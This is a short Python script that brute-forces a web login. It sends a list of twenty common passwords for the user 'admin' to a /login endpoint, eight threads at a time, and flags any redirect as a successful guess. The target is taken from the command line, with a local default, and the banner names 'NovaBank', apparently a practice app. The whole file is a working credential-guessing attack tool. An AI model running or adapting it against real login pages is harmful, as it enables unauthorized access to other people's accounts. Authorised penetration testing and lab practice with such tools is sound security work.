import requests, sys
from concurrent.futures import ThreadPoolExecutor

target = sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:5000"
user = "admin"
passwords = ["1234","admin","root","password","toor","azerty","qwerty","000000",
             "test","hello","letmein","welcome","iloveyou","dragon","monkey",
             "sunshine","princess","football","123456","abc123"]

def attempt(pw):
    try:
        r = requests.post(f"{target}/login",
                          data={"username": user, "password": pw},
                          allow_redirects=False, timeout=5)
        ok = r.status_code in (301, 302)
        print(f"[{'+' if ok else '-'}] {pw}" + ("   <- SUCCESS" if ok else ""))
    except Exception as e:
        print(f"[!] {pw}: {e}")

print(f"Brute forcing NovaBank login as '{user}' ...")
with ThreadPoolExecutor(max_workers=8) as pool:
    list(pool.map(attempt, passwords))
print("Done.")